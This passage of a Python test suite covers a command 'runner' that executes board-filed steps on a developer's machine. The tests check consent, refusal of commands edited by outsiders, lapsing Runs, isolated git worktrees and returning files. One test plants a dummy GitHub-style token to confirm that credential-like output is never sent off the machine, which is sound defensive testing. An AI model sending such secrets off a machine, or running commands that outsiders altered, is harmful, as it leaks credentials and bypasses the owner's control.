    """stdout and stderr are a terminal, ROWS by COLUMNS; stdin is /dev/null, so nothing can ask and wait (`gh` asks only
    when both are terminals), in a watch's Run (`side`) as on a typed yes; QUIET is in its environment."""
    assert person.shell("[ -t 1 ] && echo on-a-terminal || echo on-a-pipe") == (0, "on-a-terminal\n")
    assert person.shell("[ -t 2 ] && echo errors-too >&2") == (0, "errors-too\n")
    assert person.shell("[ -t 0 ] && echo in-terminal || echo in-null") == (0, "in-null\n")
    side = person.Side()
    assert person.shell("[ -t 1 ] && [ ! -t 0 ] && echo watched", side=side) == (0, "watched\n")
    assert person.shell("stty size <&1; echo $PAGER $GH_PAGER $GIT_PAGER $NO_COLOR; exit 3") == (
        3, f"{person.ROWS} {person.COLUMNS}\ncat cat cat 1\n")
    assert person.shell("printf '\\033[1;31mred\\033[0m and \\033]0;a title\\007plain\\r\\n\\033[2Knext\\r\\n'") == (
        0, "red and plain\nnext\n")
    assert person.as_printed("a\r\r\nb\x1b[?25l\x1b(Bc\x1b[0m\r\n") == "a\nbc\n"
    b = Board([a_step(command="[ -t 1 ] && echo on-a-terminal || echo on-a-pipe", expected="on-a-terminal")])
    out = person.drain(b, rules(tmp_path), "dev@wexby.example", ask=lambda q: "yes", say=lambda _: None,
                       run=person.shell)
    assert out == [person.Outcome("WX-7", "ok", 0, True)]


def test_where_no_terminal_opens_a_command_writes_to_pipes_as_before(monkeypatch):
    """Windows has no `pty`, and a box without /dev/pts opens no terminal: the runner reads pipes there, as before, its
    output and errors in one, its input still /dev/null."""
    monkeypatch.setattr(person, "pty", None)
    assert person.shell("[ -t 1 ] && echo on-a-terminal || echo on-a-pipe; echo errors >&2") == (
        0, "on-a-pipe\nerrors\n")
    assert person.shell("[ -t 0 ] && echo in-terminal || echo in-null", side=person.Side()) == (0, "in-null\n")


@pytest.mark.skipif(person.pty is None, reason="no terminal to give here (Windows): the runner reads pipes")
def test_ctrl_c_at_a_typed_yes_ends_the_command_too(monkeypatch):
    """Ctrl-C while a command runs at a typed yes reaches the runner as it reads the terminal: it ends the command, as
    subprocess.run ends it, and the interrupt goes on, so no command keeps running behind the runner."""
    started, real = [], subprocess.Popen

    def popen(*a, **kw):
        started.append(real(*a, **kw))
        return started[-1]

    def interrupted(_master):
        raise KeyboardInterrupt
    monkeypatch.setattr(person.subprocess, "Popen", popen)
    monkeypatch.setattr(person, "_read", interrupted)
    with pytest.raises(KeyboardInterrupt):
        person.shell("sleep 30")
    (p,) = started
    assert p.returncode == -signal.SIGKILL


def test_an_outsiders_edit_is_refused_though_a_role_holder_edited_after_it(tmp_path):
    """The Conductor's review of dc57474d (3): the runner read only the last edit, so an outsider's command stood once
    a role holder edited after it. Each edit counts."""
    edits = [{"by": "mallory@else.example", "at": at(20)}, {"by": "ann@wexby.example", "at": at(30)}]
    step = a_step(edited_by="ann@wexby.example", edited_at=at(30), edits=edits)
    out, _, ran, said = unasked(tmp_path, [step], runs={"WX-7": run_mark()})
    assert out == [person.Outcome("WX-7", "refused")] and ran == []
    assert "Not run: mallory@else.example, who holds no role in your rules, changed it" in said
    assert person.changed_by_outsider(a_step(edits=edits[1:]), standing_rules(tmp_path)) is None


def test_the_page_keeps_a_run_for_its_own_person_and_sees_whether_their_runner_watches(tmp_path):
    pol, led = standing_rules(tmp_path), SQLiteLedger()
    engine.apply(Event("board", "step.opened", T0, "WX-7", ANN,
                       {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        "command": "upload-key", "reply": "done", "filed_by": "ann"}, id="s1"), pol, led)
    with pytest.raises(steps.NotYours):
        steps.ask_run(pol, led, "WX-7", "ann@wexby.example", "Ann", T0)
    with pytest.raises(ValueError, match="no open step"):
        steps.ask_run(pol, led, "WX-99", "dev@wexby.example", "Dev", T0)
    steps.ask_run(pol, led, "wx-7", "dev@wexby.example", "Dev", T0)
    assert list(steps.runs_asked(led, "dev@wexby.example", T0)) == ["WX-7"] and steps.runs_asked(led, "ann", T0) == {}
    assert not steps.watching(led, "dev@wexby.example", T0)
    steps.keep_watching(led, "dev@wexby.example", "laptop", T0)
    assert steps.watching(led, "dev@wexby.example", T0 + timedelta(minutes=1))
    assert not steps.watching(led, "dev@wexby.example", T0 + steps.RUNNER_FRESH)
    steps.take_run(led, "WX-7")
    assert steps.runs_asked(led, "dev@wexby.example", T0) == {}


def test_runner_steps_watch_takes_a_run_from_the_ledger_runs_it_and_says_it_watches(tmp_path, monkeypatch):
    """`mand runner steps --watch`, one look: it keeps its mark, runs the step its person ran from the page, takes the
    Run once, and stops on Ctrl-C."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    led = SQLiteLedger(state / "ledger.db")
    engine.apply(Event("board", "step.opened", T0, "WX-7", ANN,
                       {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        "command": "upload-key", "reply": "done", "filed_by": "ann"}, id="s1"), pol, led)
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", datetime.now(timezone.utc))
    led.db.close()
    b = Board([a_step()])
    b.account = DEV
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    monkeypatch.setattr(person, "shell", lambda cmd, *_, **__: (0, "key saved"))

    def stop(_s):
        raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, stop)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    assert [ref for ref, _ in b.posted] == ["WX-7"] and "--watch" in b.posted[0][1]
    led = SQLiteLedger(state / "ledger.db")
    assert steps.runs_asked(led, "dev@wexby.example", datetime.now(timezone.utc)) == {}
    assert steps.watching(led, "dev@wexby.example", datetime.now(timezone.utc))
    landed = steps.replies(led, "dev@wexby.example", datetime.now(timezone.utc))["WX-7"]    # shown on the page (STK-4844)
    assert {k: landed[k] for k in ("result", "exit", "matched", "runner")} == {"result": "ok", "exit": 0,
                                                                               "matched": True, "runner": "lap"}
    args.watch, args.state = True, str(tmp_path / "none")
    with pytest.raises(runner_cli.CliError, match="--watch takes a person's Run from the stack's ledger"):
        runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately")


WATCH = ["/home/dev/.local/bin/mand", "-C", "/repo", "runner", "steps", "--watch", "--name", "lap"]


@pytest.mark.parametrize("installed, going, again", [
    ("abc", False, False),          # the same Mandately: it watches on
    ("def", True, False),           # a newer one, but a Run goes: it waits for the Run to end
    ("", False, False),             # nothing reads: it watches on, as it started
    ("def", False, True),           # a newer one, and no Run: it starts again on it, as the same command
])
def test_the_watch_starts_again_in_place_on_a_newer_mandately_once_no_run_goes(monkeypatch, installed, going, again):
    """On 2026-12-06 the dev box's runner kept the code it started on at 15:13 while follow-main installed newer mains
    (at 17:40 and 18:40 among them), and mandately#704's fix waited for a person's restart (cli/runner.py
    `_start_again_if_changed`)."""
    side, execs = person.Side(), []
    monkeypatch.setattr(runner_cli, "_reexec", execs.append)
    monkeypatch.setattr(runner_cli, "_installed", lambda: installed)
    monkeypatch.setattr(runner_cli.sys, "argv", WATCH)
    monkeypatch.setattr(side, "going", lambda: {"WX-7"} if going else set())
    runner_cli._start_again_if_changed("abc", side)
    assert execs == ([[runner_cli.sys.executable, "-m", "mandately.cli", *WATCH[1:]]] if again else [])
    assert side.stopping.is_set() == again


def test_runner_steps_watch_reads_what_is_installed_after_each_look(tmp_path, monkeypatch):
    """The watch reads what it started on once, and after each look whether that changed: the second look finds the
    Mandately follow-main installed meanwhile, and the runner starts again on it."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    pol, state = standing_rules(tmp_path), tmp_path / "state"
    state.mkdir()
    SQLiteLedger(state / "ledger.db").db.close()
    b = Board([])
    b.account = DEV
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    seen, execs, looks = iter(["abc", "abc", "def"]), [], []
    monkeypatch.setattr(runner_cli, "_installed", lambda: next(seen))
    monkeypatch.setattr(runner_cli, "_reexec", execs.append)
    monkeypatch.setattr(runner_cli.sys, "argv", WATCH)

    def wait(_s):
        looks.append(1)
        if len(looks) == 2:
            raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, wait)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    assert execs == [[runner_cli.sys.executable, "-m", "mandately.cli", *WATCH[1:]]]


def test_watch_auto_runs_a_failed_step_once_and_again_on_its_persons_run(tmp_path, monkeypatch):
    """A failed step stays open (`test_a_failed_runs_reply_closes_nothing_and_its_step_is_offered_again`), so --auto
    would run it on every look: it runs it once, and again on its person's Run."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    SQLiteLedger(state / "ledger.db").db.close()
    b = Board([a_step()])
    b.account = DEV
    ran, looks = [], []
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    monkeypatch.setattr(person, "shell", lambda cmd, *_, **__: ran.append(cmd) or (1, "no key"))
    before = set(threading.enumerate())

    def sleep(_s):
        deadline = time.monotonic() + 30                # the look's run ends first (it runs on a thread of its own)
        while (going := [t.name for t in set(threading.enumerate()) - before if t.name.startswith("step ")]):
            assert time.monotonic() < deadline, f"a Run still goes after 30 s: {going}"   # never a hang (STK-5232)
            threading.Event().wait(0.01)
        looks.append(1)
        if len(looks) == 3:
            led = SQLiteLedger(state / "ledger.db")
            steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", datetime.now(timezone.utc))
            led.db.close()
        if len(looks) == 5:
            raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, sleep)
    led = SQLiteLedger(state / "ledger.db")
    engine.apply(Event("board", "step.opened", T0, "WX-7", ANN,
                       {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        "command": "upload-key", "reply": "done", "filed_by": "ann"}, id="s1"), pol, led)
    led.db.close()
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=True, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    assert ran == ["upload-key", "upload-key"]                  # its first look, then its person's Run alone
    assert [text.split("\n", 1)[0] for _, text in b.posted] == ["Not done", "Not done"]


def test_runner_steps_watch_goes_on_after_a_failed_look_and_never_runs_a_run_twice(tmp_path, monkeypatch):
    """The Conductor's review of dc57474d (4): --watch caught only Ctrl-C, so a board error ended it, and a reply that
    failed after the command ran left the Run on the ledger to run again at the next start."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    led = SQLiteLedger(state / "ledger.db")
    engine.apply(Event("board", "step.opened", T0, "WX-7", ANN,
                       {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        "command": "upload-key", "reply": "done", "filed_by": "ann"}, id="s1"), pol, led)
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", datetime.now(timezone.utc))
    led.db.close()

    class Down(Board):
        def comment(self, ref, text, mention=()):
            raise RuntimeError("the board is down")
    b = Down([a_step()])
    b.account = DEV
    ran, looks = [], []
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    monkeypatch.setattr(person, "shell", lambda cmd, *_, **__: ran.append(cmd) or (0, "key saved"))

    def sleep(_s):
        looks.append(1)
        if len(looks) == 2:
            raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, sleep)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    assert len(looks) == 2 and ran == ["upload-key"]        # two looks, the step run once
    assert steps.runs_asked(SQLiteLedger(state / "ledger.db"), "dev@wexby.example", datetime.now(timezone.utc)) == {}


def test_runner_steps_for_a_person_needs_their_deputy_row_and_its_own_token(tmp_path, monkeypatch):
    from argparse import Namespace

    from mandately.cli import local
    pol = standing_rules(tmp_path)
    b = Board([a_step()])
    b.account = DEV
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    args = Namespace(state=str(tmp_path / "s"), unmerged=False, watch=False, auto=True, for_person="dev@wexby.example",
                     every="30s", name=None)
    with pytest.raises(runner_cli.CliError, match="people.yml names no deputy for dev@wexby.example"):
        runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately")


def _opened(pol, led, key="WX-7", command="upload-key", at=T0):
    engine.apply(Event("board", "step.opened", at, key, ANN,
                       {"step_id": key, "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        **({"command": command} if command else {}), "reply": "done", "filed_by": "ann"},
                       id=f"s-{key}"), pol, led)


def test_a_run_no_runner_took_lapses_said_on_its_step_and_its_person_may_take_it_back(tmp_path):
    """Review of STK-4844 (4): a Run never lapsed, so a runner started days later ran it on an old yes, and the page
    said 'runs it on its next look' for ever."""
    pol, led = standing_rules(tmp_path), SQLiteLedger()
    _opened(pol, led)
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", T0)
    later = T0 + steps.RUN_LAPSE
    assert list(steps.runs_asked(led, "dev@wexby.example", later - timedelta(seconds=1))) == ["WX-7"]
    assert steps.runs_asked(led, "dev@wexby.example", later) == {}       # a runner back now runs nothing
    steps.expire(led, later)
    assert led.marks(steps.RUN) == {}
    landed = steps.replies(led, "dev@wexby.example", later)["WX-7"]
    assert (landed["result"], landed["why"]) == (steps.LAPSED, steps.LAPSED_WHY)
    steps.expire(led, later + timedelta(minutes=1))                     # said once
    assert steps.replies(led, "dev@wexby.example", later)["WX-7"]["at"] == later
    # its person takes it back before then; nobody else can
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", later)
    with pytest.raises(steps.NotYours):
        steps.withdraw_run(pol, led, "WX-7", "ann@wexby.example")
    steps.withdraw_run(pol, led, "wx-7", "dev@wexby.example")
    assert steps.runs_asked(led, "dev@wexby.example", later) == {}
    with pytest.raises(ValueError, match="No Run waits on WX-7"):
        steps.withdraw_run(pol, led, "WX-7", "dev@wexby.example")
    # a Run of a step that closed goes with no word
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", later)
    engine.apply(Event("board", "step.closed", later, "WX-7", DEV, {"step_id": "WX-7", "result": "ok"}, id="c"),
                 pol, led)
    steps.expire(led, later + steps.RUN_LAPSE)
    assert led.marks(steps.RUN) == {}


def test_run_is_refused_on_a_step_with_no_command(tmp_path):
    """Review of STK-4844 (4): a direct POST wrote a Run on a step with no command, which the runner took and skipped
    with no word."""
    pol, led = standing_rules(tmp_path), SQLiteLedger()
    _opened(pol, led, command=None)
    with pytest.raises(ValueError, match="WX-7 has no command to run"):
        steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", T0)
    assert led.marks(steps.RUN) == {}


def test_one_runs_error_is_its_own_and_a_run_of_a_step_not_open_is_taken_and_said(tmp_path, monkeypatch):
    """Review of STK-4844 (5): Run on A and on B, and A's reply hits a network error: B's Run was taken unrun and
    unsaid. Runs go side by side now (person.Side), so A's error ends A's run alone: B runs and replies, and a Run of
    a step the board does not show open is taken and said."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    led = SQLiteLedger(state / "ledger.db")
    now = datetime.now(timezone.utc)
    for key in ("WX-7", "WX-8", "WX-9"):
        _opened(pol, led, key, at=now - timedelta(minutes=1))
        steps.ask_run(pol, led, key, "dev@wexby.example", "Dev", now)
    led.db.close()

    class Flaky(Board):
        dropped = False

        def comment(self, ref, text, mention=()):
            if ref == "WX-7" and not self.dropped:     # A's first reply, whichever run posts first
                self.dropped = True
                raise RuntimeError("the network dropped")
            return super().comment(ref, text, mention)
    b = Flaky([a_step(ref="WX-7"), a_step(ref="WX-8")])     # WX-9 is not open for them on the board
    b.account = DEV
    ran, looks = [], []
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    monkeypatch.setattr(person, "shell", lambda cmd, *_, **__: ran.append(cmd) or (0, "key saved"))

    def sleep(_s):
        looks.append(1)
        if len(looks) == 2:
            raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, sleep)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    assert len(looks) == 2 and ran == ["upload-key", "upload-key"]      # A and B, each once
    led = SQLiteLedger(state / "ledger.db")
    got = steps.replies(led, "dev@wexby.example", datetime.now(timezone.utc))
    assert steps.runs_asked(led, "dev@wexby.example", datetime.now(timezone.utc)) == {}
    assert (got["WX-7"]["result"], got["WX-8"]["result"], got["WX-9"]["result"], got["WX-9"]["why"]) == (
        "unposted", "ok", "refused", "the board does not show the step open for you")


# --- each command in a checkout of its own, a watch's Runs side by side ----------------------------------------------
def _git(where: Path, *args: str) -> str:
    return subprocess.run(["git", "-C", str(where), *args], check=True, capture_output=True, text=True).stdout.strip()


def _repo(tmp_path: Path) -> Path:
    """A repository on branch `trunk` with a.txt, and a clone of it whose origin/HEAD is trunk."""
    origin = tmp_path / "origin"
    origin.mkdir()
    _git(origin, "init", "-q", "-b", "trunk")
    (origin / "a.txt").write_text("one\n")
    _git(origin, "add", "a.txt")
    _git(origin, "-c", "user.name=Dev", "-c", "user.email=dev@wexby.example", "commit", "-q", "-m", "one")
    _git(tmp_path, "clone", "-q", str(origin), "clone")
    return tmp_path / "clone"


def test_each_command_runs_in_a_checkout_of_its_own_and_leaves_the_persons_checkout_as_it_was(tmp_path):
    """STK-4860's step ran `git switch --detach origin/main && npm ci` where its runner started, the dev box's shared
    checkout (2026-12-04): a command now runs in a git worktree of the default branch, made for it, removed after."""
    clone = _repo(tmp_path)
    (tmp_path / "origin" / "a.txt").write_text("two\n")        # main moved on, and the clone has fetched it
    _git(tmp_path / "origin", "-c", "user.name=Dev", "-c", "user.email=dev@wexby.example", "commit", "-qam", "two")
    _git(clone, "fetch", "-q")
    (clone / "mine.txt").write_text("unsaved\n")                # the person's own work in progress
    code, out = person.in_checkout(clone)(
        "pwd -P && cat a.txt && git switch -q --detach && touch made.txt && test ! -e mine.txt")
    where, text_ = Path(out.splitlines()[0]), out.splitlines()[1]
    assert code == 0 and text_ == "two" and where.name.startswith("mand-step-") and not where.exists()
    assert _git(clone, "symbolic-ref", "--short", "HEAD") == "trunk" and (clone / "a.txt").read_text() == "one\n"
    assert (clone / "mine.txt").exists() and not (clone / "made.txt").exists()
    assert len(_git(clone, "worktree", "list").splitlines()) == 1


class FileBoard(Board):
    """A board that takes files on a comment (`comment_files`), or refuses them with `refuse`."""
    def __init__(self, open_steps, refuse=False):
        super().__init__(open_steps)
        self.sent, self.refuse = [], refuse

    def comment_files(self, ref, text, files):
        if self.refuse:
            raise ValueError("multica: the board took out.json and gave no id for it")
        self.sent.append((ref, text, dict(files)))
        return "c-2"


def sends(tmp_path, step, run, board=None):
    b, said = board or FileBoard([step]), []
    out = person.drain(b, rules(tmp_path), "dev@wexby.example", ask=lambda q: "yes", say=said.append, run=run)
    return out, b, "\n".join(said)


def test_a_step_sends_back_the_files_it_names_to_its_request_once_its_run_worked(tmp_path):
    """`returns` (core.steps `returned`): the runner says which files leave the machine, and where, before it runs; it
    reads them in the checkout the command ran in before that goes (`collect`), and after a run that worked attaches
    those files, and only those, to the request the step serves, as a note that wakes nobody. Its reply says what it
    sent and where; what the command printed stays here. STK-4645, STK-4710, STK-4796 and STK-4837 attached theirs from
    the command, on a card that never named them."""
    clone, far = _repo(tmp_path), tmp_path / "far.json"
    step = a_step(command=f"printf '{{\"v\": 1}}' > volume.json && mkdir -p sub && printf 'a,b' > sub/sets.csv && "
                          f"printf far > {far} && touch left.txt && echo saved {SECRET}",
                  returns=f"volume.json, sub/sets.csv, {far}")
    out, b, said = sends(tmp_path, step, person.in_checkout(clone))
    assert out == [person.Outcome("WX-7", "ok", 0, True)]
    assert f"After a run that worked, your runner attaches `volume.json`, `sub/sets.csv` and `{far}` to WX-1." \
           in said and said.index("attaches") < said.rindex(SECRET)       # said before what it printed
    ((ref, note, files),) = b.sent
    assert ref == "WX-1" and files == {"volume.json": b'{"v": 1}', "sets.csv": b"a,b", "far.json": b"far"}
    assert note == "/note WX-7 sent back `volume.json`, `sets.csv` and `far.json` from dev@wexby.example's machine, " \
                   "after its command worked."
    ((on, text_),) = b.posted
    assert on == "WX-7" and text_.startswith("done\n\n") and SECRET not in text_ and SECRET not in note
    assert text_.endswith("It sent back `volume.json`, `sets.csv` and `far.json` to WX-1. What it printed stays on my "
                          "machine.")
    assert b.closed == ["WX-7"] and len(_git(clone, "worktree", "list").splitlines()) == 1
    out, b, _ = sends(tmp_path, a_step(command="printf x > out.json && echo saved", returns="out.json",
                                       request=None), person.in_checkout(clone))
    assert out[0].result == "ok" and [r for r, _, _ in b.sent] == ["WX-7"]     # no request: the step keeps it


def test_stk_5083_a_run_from_the_page_sends_back_its_files_through_the_watchs_board_for_one_step(tmp_path):
    """STK-5083 on 2026-12-06: the first step with `returns` ran from the page, and `mand runner steps --watch` said
    the board did not take `health.txt` (AttributeError): each Run's thread sees the board as `_OneStep`, which had no
    `comment_files`. It passes on every board method person.drain calls."""
    clone = _repo(tmp_path)
    step = a_step(command="printf ok > health.txt && echo saved", returns="health.txt")
    inner = FileBoard([step])
    out, _, _ = sends(tmp_path, step, person.in_checkout(clone), runner_cli._OneStep(inner, step))
    assert out[0].result == "ok" and [(r, f) for r, _, f in inner.sent] == [("WX-1", {"health.txt": b"ok"})]
    calls = set(re.findall(r"\bboard\.(\w+)\(", inspect.getsource(person)))
    assert calls and calls <= {n for n in vars(runner_cli._OneStep) if not n.startswith("_")}


@pytest.mark.parametrize("command, why", [
    ("echo saved", "it made no `out.json`"),
    ("mkdir out.json && echo saved", "`out.json` is not a file"),
    ("printf 'token=ghp_0123456789abcdefABCDEF0123456789abcd' > out.json && echo saved",
     "`out.json` holds what looks like a credential (github-token), so it was not sent"),
    ("head -c 2000 /dev/zero > out.json && echo saved", "`out.json` is 2 KB, over the 1 KB a step sends back"),
])
def test_a_step_whose_file_is_missing_too_big_or_holds_a_credential_sends_nothing_and_stays_open(
        tmp_path, monkeypatch, command, why):
    """All or none, and none of it a credential, which never leaves the machine whatever the step says: the step stays
    open, `Not done`, saying why, and the page and the agent that filed it read why (core.steps `ran`, core.health
    `failed_steps`)."""
    monkeypatch.setattr(person, "MAX_RETURN_BYTES", 1000)
    clone = _repo(tmp_path)
    out, b, said = sends(tmp_path, a_step(command=command, returns="out.json"), person.in_checkout(clone))
    assert out == [person.Outcome("WX-7", "failed", 0, True)] and out[0].why == why and b.sent == []
    ((_, text_),) = b.posted
    assert text_.startswith(steps.NOT_DONE) and f"its output contained the expected text, but {why}. The output " \
                                                 "stays on my machine. The step stays open" in text_
    assert f"Not sent: {why}." in said and b.closed == []


def test_a_step_sends_nothing_back_when_its_command_failed_or_the_board_refused_the_files(tmp_path):
    clone = _repo(tmp_path)
    out, b, _ = sends(tmp_path, a_step(command="printf x > out.json && exit 3", returns="out.json"),
                      person.in_checkout(clone))
    assert out == [person.Outcome("WX-7", "failed", 3, False)] and b.sent == [] and out[0].why is None
    step = a_step(command="printf x > out.json && echo saved", returns="out.json")
    out, b, _ = sends(tmp_path, step, person.in_checkout(clone), FileBoard([step], refuse=True))
    assert out[0].result == "failed" and out[0].why == "the board did not take `out.json` (ValueError)"
    assert b.posted[0][1].startswith(steps.NOT_DONE) and b.closed == []


def test_a_run_pressed_before_what_a_step_sends_back_changed_is_refused_and_its_standing_consent_runs_none(tmp_path):
    """The Run's hash holds what the step sends back (core.steps `digest`): a `returns` changed after its person pressed
    Run is refused, as a changed command is. A standing consent runs a command and sends no file: a step that sends one
    back waits for its person, who sees it named first."""
    step = a_step(returns="out.json")
    assert steps.digest("upload-key") != steps.digest("upload-key", "out.json") == steps.digest("upload-key",
                                                                                                " out.json ,")
    assert steps.digest("upload-key", None) == steps.digest("upload-key", "")
    told = []
    out, _, ran, said = unasked(tmp_path, [step], runs={"WX-7": run_mark()}, told=told.append)
    assert ran == [] and [(o.result, o.why) for o in told] == [
        ("refused", "its command or what it sends back is not the one you pressed Run on")]
    out, posted, ran, _ = unasked(tmp_path, [step], auto=True)
    assert out == [person.Outcome("WX-7", "skipped")] and ran == [] and posted == []


def test_outside_a_repository_a_command_runs_where_the_runner_started(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    assert person.in_checkout(tmp_path)("pwd -P") == (0, f"{tmp_path.resolve()}\n")


def test_a_step_whose_checkout_cannot_be_made_is_refused_unrun(tmp_path):
    def broken(cmd):
        raise person.NoCheckout("fatal: not a valid object name")
    b, said = Board([a_step()]), []
    out = person.drain(b, rules(tmp_path), "dev@wexby.example", ask=lambda q: "yes", say=said.append, run=broken)
    assert out == [person.Outcome("WX-7", "refused")] and b.posted == []
    assert "Not run: no checkout could be made for it (fatal: not a valid object name)" in "\n".join(said)


def test_runs_go_side_by_side_up_to_the_cap_and_never_twice():
    side, release = person.Side(cap=2), threading.Event()
    assert side.start("WX-7", release.wait) and side.start("WX-8", release.wait)
    assert not side.start("WX-7", release.wait)                 # it runs already
    assert not side.start("WX-9", release.wait)                 # two run: the cap
    release.set()
    side.stop()
    assert side.going() == set() and not side.start("WX-9", release.wait)     # stopped: nothing starts


def test_the_runner_ends_a_command_still_going_and_posts_nothing_for_it():
    """Ctrl-C at the runner: the command runs in a session of its own, so the runner ends it itself, and its step gets
    no reply, never a `failed` for a command the runner ended."""
    side, got = person.Side(), []

    def work():
        try:
            got.append(person.shell("sleep 30; echo late", side=side))
        except person.Stopped:
            got.append("stopped")
    assert side.start("WX-7", work)
    deadline = time.monotonic() + 5
    while not side._procs and time.monotonic() < deadline:
        time.sleep(0.01)
    began = time.monotonic()
    side.stop(wait=10)
    assert got == ["stopped"] and time.monotonic() - began < 5 and side.going() == set()


def test_a_run_the_watch_took_is_kept_as_taken_while_it_goes_seen_on_each_look_and_gone_with_its_reply(tmp_path,
                                                                                                       monkeypatch):
    """STK-5034 (2026-12-06): its person pressed Run, their runner took it, and its command ran 10 minutes; the take
    removed the Run's mark and nothing else was kept, so the page offered Run as if nobody had pressed it. The watch
    keeps a taken Run as TAKEN with its runner's name, sees it again on each look while its command still goes
    (core.steps `keep_running`), and its reply ends it (`ran`)."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    led = SQLiteLedger(state / "ledger.db")
    now = datetime.now(timezone.utc)
    _opened(pol, led, "WX-7", "serve-app", at=now - timedelta(minutes=1))
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", now)
    led.db.close()
    b = Board([a_step(ref="WX-7", command="serve-app")])
    b.account = DEV
    release, looks = threading.Event(), []
    started = threading.Event()

    def shell(cmd, *_, **__):
        started.set()
        release.wait(10)
        return 0, "key saved"
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    monkeypatch.setattr(person, "shell", shell)

    def sleep(_s):
        started.wait(5)
        led = SQLiteLedger(state / "ledger.db")
        try:
            taken = steps.runs_taken(led, "dev@wexby.example", datetime.now(timezone.utc))["WX-7"]
            looks.append((taken["runner"], taken["going"], taken["seen"]))
            if len(looks) == 1:             # as if the last look were long ago: the next look sees it again
                mark = json.loads(led.marks(steps.TAKEN)[steps.TAKEN + "WX-7"])
                led.set_mark(steps.TAKEN + "WX-7", json.dumps({**mark, "seen": (now - timedelta(hours=1)).isoformat()}))
                return
        finally:
            led.db.close()
        release.set()
        raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, sleep)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    assert [(runner, going) for runner, going, _ in looks] == [("lap", True), ("lap", True)]
    assert looks[1][2] > now                                   # the second look saw it again, past the backdated mark
    assert [ref for ref, _ in b.posted] == ["WX-7"]
    led = SQLiteLedger(state / "ledger.db")
    try:
        assert steps.runs_taken(led, "dev@wexby.example", datetime.now(timezone.utc)) == {}
        assert steps.replies(led, "dev@wexby.example", datetime.now(timezone.utc))["WX-7"]["result"] == "ok"
    finally:
        led.db.close()


def test_runner_steps_watch_lands_a_quick_run_while_a_long_one_still_goes(tmp_path, monkeypatch):
    """STK-4860's step started Metro, which held the runner as long as it ran: no other Run was taken, and its mark
    went stale, so the page turned Run off. Side by side, B's reply lands while A still runs."""
    from argparse import Namespace

    from mandately.cli import local
